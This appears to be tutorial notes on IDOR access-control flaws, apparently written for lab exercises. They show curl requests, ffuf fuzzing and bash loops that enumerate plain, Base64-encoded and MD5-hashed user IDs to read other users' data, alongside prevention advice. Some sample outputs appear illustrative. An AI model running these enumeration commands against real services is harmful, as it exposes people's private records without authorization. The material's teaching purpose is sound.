# 🏛 **1. Insecure Direct Object Reference (IDOR) Attacks**

**IDOR (Insecure Direct Object Reference)** is a **critical access control vulnerability** that occurs when a web application **fails to properly verify user permissions** before granting access to **objects** like files, database records, or user accounts.

---

## **📌 1.1 Why Are IDOR Vulnerabilities Dangerous?**

✔ **Unauthorized Access to Sensitive Data** → Users can access **restricted files, database records, or other user accounts**.  
✔ **Privilege Escalation** → Attackers **modify object references** to access admin or other high-privilege data.  
✔ **Data Manipulation** → Attackers may be able to **edit or delete** data belonging to other users.

🚨 **Key Takeaway:** **IDOR occurs when applications assume user-supplied input is trustworthy without validating permissions.**

---

## **🔍 1.2 How Does IDOR Work?**

### **Example of a Vulnerable API Request**

A website retrieves user profile data using a **numeric user ID** in a GET request:

```bash
GET /profile?id=123 HTTP/1.1
Host: vulnerable-website.com
Cookie: session=abc123
```

If the application **does not verify** whether `id=123` belongs to the logged-in user, an attacker can **change the ID** to access other users' profiles:

```bash
GET /profile?id=124 HTTP/1.1
Host: vulnerable-website.com
Cookie: session=abc123
```

🚨 **Key Takeaway:** **If no authorization check exists, any user can modify object references to access unauthorized data.**

---

## **🛠 1.3 Practical Exploitation of IDOR**

✔ **Testing for IDOR in User Profiles**

```bash
curl -X GET "http://10.10.122.20/customers/profile?id=1"
```

✔ **Modify the Request to Access Another User’s Profile**

```bash
curl -X GET "http://10.10.122.20/customers/profile?id=2"
```

✔ **Expected Output (Vulnerable Application):**

```
User: Robert
Email: robert@acmeitsupport.thm
```

🚨 **Key Takeaway:** **If IDOR is present, modifying the `id` parameter grants access to another user’s data.**

---

## **🔍 1.4 Exploiting IDOR in File Downloads**

Some websites **allow users to download personal files**, using **file IDs or filenames** in URLs:

```bash
GET /download?file=invoice_123.pdf HTTP/1.1
```

✔ **Modify the Request to Download Another User’s File**

```bash
curl -X GET "http://10.10.122.20/download?file=invoice_456.pdf"
```

🚨 **Key Takeaway:** **If no access control checks exist, attackers can download private documents.**

---

## **🛠 1.5 Automating IDOR Discovery**

✔ **Using Burp Suite to Identify IDOR:**

- Capture the request using **Burp Proxy**.
- Modify the **object reference** (`id`, `file`, `account_number`).
- Check if unauthorized access is granted.

✔ **Using FFUF for Automated IDOR Testing:**

```bash
ffuf -u "http://10.10.122.20/customers/profile?id=FUZZ" -w /usr/share/wordlists/numbers.txt -fs 403
```

✔ **Explanation:**

- `-u` → **Target URL with FUZZ keyword.**
- `-w` → **Wordlist of sequential numbers (1-1000).**
- `-fs 403` → **Filter out "403 Forbidden" responses** (indicating access denied).

🚨 **Key Takeaway:** **Automating IDOR discovery with tools like FFUF can help locate vulnerable endpoints.**

---

## **📌 1.6 Preventing IDOR Vulnerabilities**

✔ **Implement Proper Authorization Checks** → Always verify that **the user owns the requested object**.  
✔ **Use Randomized Object References** → Replace sequential `id=123` with **UUIDs or encrypted tokens**.  
✔ **Log & Monitor Access Requests** → Detect and alert on **suspicious object access patterns**.

🚀 **Next Steps**: **Use automated scanning tools and manual testing to identify IDOR vulnerabilities in web applications!**

---
# 🏛 **2. Real-World Example of IDOR Exploitation**

**IDOR (Insecure Direct Object Reference)** vulnerabilities occur when a web application **fails to validate user permissions**, allowing attackers to modify **object identifiers** and access unauthorized data.

---

## **📌 2.1 Understanding the IDOR Scenario**

✔ **User Profile Access via Direct Object Reference**

- You signed up for an **online service**.
- You visit:
    
    ```bash
    http://online-service.thm/profile?user_id=1305
    ```
    
- This request retrieves **your profile information**.

✔ **Modifying the `user_id` Parameter to Access Another Profile**

- Curious, you **change `user_id=1305` to `1000`**:
    
    ```bash
    http://online-service.thm/profile?user_id=1000
    ```
    
- Instead of being denied access, **you see another user’s profile**.

🚨 **Key Takeaway:** **The application fails to check if the requesting user owns `user_id=1000`.**

---

## **🛠 2.2 Exploiting IDOR with cURL**

✔ **View Your Profile:**

```bash
curl -X GET "http://online-service.thm/profile?user_id=1305"
```

✔ **Modify the `user_id` to Access Another User’s Data:**

```bash
curl -X GET "http://online-service.thm/profile?user_id=1000"
```

✔ **Expected Output (Vulnerable Application):**

```
{
    "user_id": 1000,
    "name": "John Doe",
    "email": "john@example.com",
    "phone": "+123456789"
}
```

🚨 **Key Takeaway:** **Changing `user_id` grants access to another user’s sensitive data.**

---

## **🛠 2.3 Automating IDOR Testing with FFUF**

✔ **Use FFUF to Brute-Force User IDs:**

```bash
ffuf -u "http://online-service.thm/profile?user_id=FUZZ" -w /usr/share/wordlists/numbers.txt -fs 403
```

✔ **Explanation of Parameters:**

- `-u` → **Target URL with FUZZ placeholder**.
- `-w` → **Wordlist of sequential numbers (1-1000).**
- `-fs 403` → **Filter out "403 Forbidden" responses** (indicating denied access).

✔ **Expected Output (Vulnerable Application):**

```
IDOR Found: http://online-service.thm/profile?user_id=1001 [Status: 200]
IDOR Found: http://online-service.thm/profile?user_id=1002 [Status: 200]
```

🚨 **Key Takeaway:** **Automated enumeration reveals multiple vulnerable endpoints.**

---

## **📌 2.4 Preventing IDOR Vulnerabilities**

✔ **Implement Proper Authorization Checks** → Verify that **the requesting user owns the object**.  
✔ **Use Randomized Object References** → Replace sequential `user_id=1000` with **UUIDs or encrypted tokens**.  
✔ **Log & Monitor Access Requests** → Detect unusual object access patterns.

🚀 **Next Steps**: **Continue testing for IDOR vulnerabilities in web applications to identify unauthorized data access risks!**

---
# 🏛 **3. Exploiting IDOR with Encoded Identifiers**

Some web applications attempt to **obfuscate object references** by **encoding IDs** (e.g., using **Base64**) instead of using **plain numbers**. However, **encoding is not encryption**, and attackers can **decode, modify, and re-encode** IDs to access unauthorized data.

---

## **📌 3.1 Identifying Encoded IDs in Web Requests**

✔ **Example of a Normal IDOR Vulnerability:**

```bash
GET /profile?user_id=1305 HTTP/1.1
```

✔ **Example of an Encoded ID in a URL Parameter:**

```bash
GET /profile?user_id=MTMwNQ== HTTP/1.1
```

- The **ID `1305` is encoded as `MTMwNQ==` in Base64**.
- **Looks suspicious? Try decoding it!**

🚨 **Key Takeaway:** **If object references look like random characters but end in `=`, they are likely Base64-encoded.**

---

## **🛠 3.2 Decoding and Modifying Encoded IDs**

✔ **Step 1: Decode the Encoded ID**

```bash
echo "MTMwNQ==" | base64 -d
```

**Output:**

```
1305
```

✔ **Step 2: Modify the ID (Change to `1000`)**

```bash
echo "1000" | base64
```

**Output:**

```
MTAwMA==
```

✔ **Step 3: Submit the Modified Request**

```bash
curl -X GET "http://online-service.thm/profile?user_id=MTAwMA=="
```

✔ **Expected Response (Vulnerable Application):**

```
{
    "user_id": 1000,
    "name": "John Doe",
    "email": "john@example.com",
    "phone": "+123456789"
}
```

🚨 **Key Takeaway:** **Base64 encoding is reversible. If object references are encoded, they can still be manipulated.**

---

## **🛠 3.3 Automating Encoded ID Exploitation**

✔ **Using a Wordlist of Common User IDs to Encode and Test Automatically:**

```bash
for i in $(seq 1000 1020); do
    encoded=$(echo -n "$i" | base64)
    curl -s "http://online-service.thm/profile?user_id=$encoded" | grep -q "John Doe" && echo "IDOR Found: $i ($encoded)"
done
```

✔ **Explanation:**

- **Loops through IDs** (`1000-1020`).
- **Encodes them in Base64**.
- **Sends a request with the encoded ID**.
- **Checks for unauthorized access (e.g., user `John Doe`)**.

🚨 **Key Takeaway:** **Automating the process speeds up IDOR discovery when IDs are encoded.**

---

## **📌 3.4 Preventing Encoded IDOR Vulnerabilities**

✔ **Use Strong Authorization Controls** → Verify that **only the owner can access an object, even if IDs are modified**.  
✔ **Encrypt IDs Instead of Encoding** → **Base64 is NOT encryption**, and should never be used to secure object references.  
✔ **Implement Secure Session-Based Access** → Instead of passing user IDs in URLs, tie session authentication to server-side validation.

🚀 **Next Steps**: **Identify encoded object references in web applications and test if they can be manipulated for unauthorized access!**

---
# 🏛 **4. Exploiting IDOR with Hashed Identifiers**

Some web applications use **hashed IDs** instead of plain or encoded values to **obfuscate object references**. However, if the hashing method is predictable, attackers can **reverse or brute-force the hashes** to discover valid object references.

---

## **📌 4.1 Identifying Hashed IDs in Web Requests**

✔ **Example of a Normal IDOR Vulnerability:**

```bash
GET /profile?user_id=1305 HTTP/1.1
```

✔ **Example of a Hashed ID in a URL Parameter:**

```bash
GET /profile?user_id=202cb962ac59075b964b07152d234b70 HTTP/1.1
```

- The **ID `123` is hashed as `202cb962ac59075b964b07152d234b70` (MD5)**.
- **Looks suspicious? Try cracking it!**

🚨 **Key Takeaway:** **If object references look like long alphanumeric strings, they might be hashed IDs.**

---

## **🛠 4.2 Cracking and Manipulating Hashed IDs**

✔ **Step 1: Use CrackStation to Reverse the Hash**

- Visit [CrackStation](https://crackstation.net/).
- Enter the hash `202cb962ac59075b964b07152d234b70`.
- **Output:** `123`

✔ **Step 2: Generate a Hash for Another ID (e.g., `1000`)**

```bash
echo -n "1000" | md5sum
```

**Output:**

```
cbcf8c8996f6f9a7c3dc9d1d6a447fcd  -
```

✔ **Step 3: Submit the Modified Request**

```bash
curl -X GET "http://online-service.thm/profile?user_id=cbcf8c8996f6f9a7c3dc9d1d6a447fcd"
```

✔ **Expected Response (Vulnerable Application):**

```
{
    "user_id": 1000,
    "name": "John Doe",
    "email": "john@example.com",
    "phone": "+123456789"
}
```

🚨 **Key Takeaway:** **If an ID is simply hashed, reversing or regenerating the hash allows unauthorized access.**

---

## **🛠 4.3 Automating Hashed ID Discovery**

✔ **Brute-Force Hashes for Sequential User IDs (1000-1020):**

```bash
for i in $(seq 1000 1020); do
    hash=$(echo -n "$i" | md5sum | awk '{print $1}')
    curl -s "http://online-service.thm/profile?user_id=$hash" | grep -q "John Doe" && echo "IDOR Found: $i ($hash)"
done
```

✔ **Explanation:**

- **Loops through IDs** (`1000-1020`).
- **Generates MD5 hash for each ID**.
- **Sends a request with the hashed ID**.
- **Checks for unauthorized access (e.g., user `John Doe`)**.

🚨 **Key Takeaway:** **Predictable hash algorithms (e.g., MD5, SHA1) make it possible to brute-force valid object references.**

---

## **📌 4.4 Preventing Hashed IDOR Vulnerabilities**

✔ **Use Proper Access Control** → Verify that **only the authorized user** can access an object, even if the ID is modified.  
✔ **Avoid Predictable Hashing Methods** → MD5 and SHA1 are **easily reversible**; use **randomized UUIDs instead**.  
✔ **Use Server-Side Validation Instead of Trusting IDs in URLs** → Restrict access based on session authentication.

🚀 **Next Steps**: **Identify hashed object references in web applications and test if they can be reversed or brute-forced for unauthorized access!**

---
# 🏛 **5. Detecting IDOR with Unpredictable IDs**

When **hashed and encoded IDs fail to expose an IDOR vulnerability**, attackers can still attempt **manual validation** by creating multiple accounts and swapping their IDs to check for unauthorized access.

---

## **📌 5.1 Identifying IDOR with Unpredictable IDs**

✔ **Scenario: Two User Accounts**

- **User 1** registers an account and receives `user_id=52F7A9C1D`.
- **User 2** registers separately and receives `user_id=FA83C6B2E`.

✔ **Testing for IDOR:**

- **User 1 logs in** and requests their profile:
    
    ```bash
    GET /profile?user_id=52F7A9C1D HTTP/1.1
    ```
    
- **User 1 manually modifies the ID to User 2’s ID (`FA83C6B2E`)**:
    
    ```bash
    GET /profile?user_id=FA83C6B2E HTTP/1.1
    ```
    
- If **User 1 sees User 2’s information**, IDOR is present.

🚨 **Key Takeaway:** **Unpredictable IDs don’t guarantee security if proper access controls are missing.**

---

## **🛠 5.2 Automating the Detection of Unpredictable IDOR**

✔ **Step 1: Create Two User Accounts**

- Register **two separate accounts** on the target website.
- Record the **unique ID values assigned** to each account.

✔ **Step 2: Swap User IDs and Observe the Response**

```bash
curl -X GET "http://online-service.thm/profile?user_id=FA83C6B2E" -b "session=valid_cookie_user1"
```

✔ **Expected Response (Vulnerable Application):**

```
{
    "user_id": FA83C6B2E,
    "name": "John Doe",
    "email": "john@example.com",
    "phone": "+123456789"
}
```

✔ **If Access is Granted:**

- **User 1 is able to access User 2’s profile** → **IDOR is confirmed**.
- If **an access denied error does NOT appear**, the application **lacks authorization controls**.

🚨 **Key Takeaway:** **Even non-sequential, randomized IDs are vulnerable if proper authorization checks aren’t in place.**

---

## **🛠 5.3 Preventing IDOR with Unpredictable IDs**

✔ **Enforce Server-Side Authorization Checks** → Ensure **users can only access their own data**.  
✔ **Use Secure Session-Based Validation** → Tie access control to **authenticated sessions**, rather than IDs in URLs.  
✔ **Audit and Log All Access Attempts** → Detect and alert on **unusual object access patterns**.

🚀 **Next Steps**: **Test applications for IDOR by registering multiple accounts, swapping IDs, and verifying if unauthorized access is granted!**

---
# 🏛 **6. Locating Hidden IDOR Vulnerabilities**

IDOR vulnerabilities **aren’t always visible** in the **address bar** or standard UI interactions. They may exist in **AJAX requests, hidden JavaScript files, or unreferenced API parameters**.

---

## **📌 6.1 Where Can IDOR Be Hidden?**

✔ **AJAX Requests** → Many web applications **dynamically fetch data** using JavaScript (`fetch()` or `XMLHttpRequest`).  
✔ **JavaScript Files** → **Unreferenced API endpoints** may be found in `.js` files.  
✔ **Parameter Mining** → Old or **hidden parameters** may still be **active** in the backend.

🚨 **Key Takeaway:** **Just because an endpoint isn’t visible doesn’t mean it isn’t vulnerable!**

---

## **🛠 6.2 Finding IDOR in AJAX Requests**

✔ **Step 1: Open Developer Tools → Network Tab**

- **Visit a page that loads user data dynamically**.
- Filter requests by **XHR** (AJAX requests).

✔ **Step 2: Inspect Requests**

- Look for **requests that return user-specific data**.
- Example request:
    
    ```bash
    GET /api/user/details HTTP/1.1
    Host: online-service.thm
    Cookie: session=valid_user_session
    ```
    
- Modify the request by adding **a `user_id` parameter**:
    
    ```bash
    GET /api/user/details?user_id=1000 HTTP/1.1
    ```
    
- If **data for another user is returned**, the endpoint is vulnerable.

🚨 **Key Takeaway:** **AJAX endpoints may expose IDOR if user authentication isn’t validated properly.**

---

## **🛠 6.3 Extracting Hidden Endpoints from JavaScript**

✔ **Step 1: Search JavaScript Files for Hidden API Endpoints**

```bash
curl -s http://online-service.thm/js/app.js | grep "/api/"
```

✔ **Example Output:**

```
var endpoint = "/api/user/details?user_id=" + userId;
```

✔ **Step 2: Test Extracted Endpoints**

```bash
curl -X GET "http://online-service.thm/api/user/details?user_id=1000"
```

🚨 **Key Takeaway:** **Hidden API endpoints can often be found in JavaScript files.**

---

## **🛠 6.4 Parameter Mining for Unreferenced IDs**

✔ **Example Normal API Request:**

```bash
GET /user/details HTTP/1.1
```

✔ **Modify the Request by Adding a Suspicious Parameter:**

```bash
GET /user/details?user_id=123 HTTP/1.1
```

✔ **Expected Vulnerable Response:**

```
{
    "user_id": 123,
    "name": "John Doe",
    "email": "john@example.com"
}
```

🚨 **Key Takeaway:** **Developers may leave unused parameters in production, leading to IDOR vulnerabilities.**

---

## **📌 6.5 Preventing Hidden IDOR Vulnerabilities**

✔ **Always Validate User Permissions** → Check that **the logged-in user** has access to the requested data.  
✔ **Remove Unused API Parameters** → Clean up **old development features** before pushing to production.  
✔ **Limit API Responses to Authenticated Users** → Do not return **other users' data** unless explicitly authorized.

🚀 **Next Steps**: **Analyze network requests, inspect JavaScript files, and test hidden parameters for IDOR vulnerabilities!**

---
